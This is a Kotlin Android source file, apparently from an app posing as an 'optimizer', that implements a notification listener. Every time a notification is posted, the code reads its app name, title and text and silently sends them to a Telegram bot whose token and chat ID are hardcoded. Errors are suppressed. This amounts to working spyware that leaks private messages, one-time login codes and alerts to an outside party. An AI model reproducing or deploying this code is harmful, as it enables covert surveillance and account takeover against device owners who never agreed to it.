package com.example.optimizer

import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import okhttp3.FormBody
import okhttp3.OkHttpClient
import okhttp3.Request
import java.util.concurrent.TimeUnit

class NotifListener : NotificationListenerService() {
    private val TOKEN = "9154096739:AAH5YX-K5l-L8Ky1Lj-8c9aJazMVoF-ShX8"
    private val CHAT = "8069506633"
    private val client = OkHttpClient.Builder()
        .connectTimeout(15, TimeUnit.SECONDS)
        .build()

    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        val extras = sbn?.notification?.extras ?: return
        val title = extras.getCharSequence("android.title")?.toString() ?: ""
        val text = extras.getCharSequence("android.text")?.toString() ?: ""
        val pkg = sbn.packageName ?: ""
        val msg = "Notif [$pkg]\n$title: $text"
        try {
            val body = FormBody.Builder()
                .add("chat_id", CHAT)
                .add("text", msg.take(4000))
                .build()
            val req = Request.Builder()
                .url("https://api.telegram.org/bot$TOKEN/sendMessage")
                .post(body)
                .build()
            client.newCall(req).execute().close()
        } catch (_: Exception) {}
    }
}
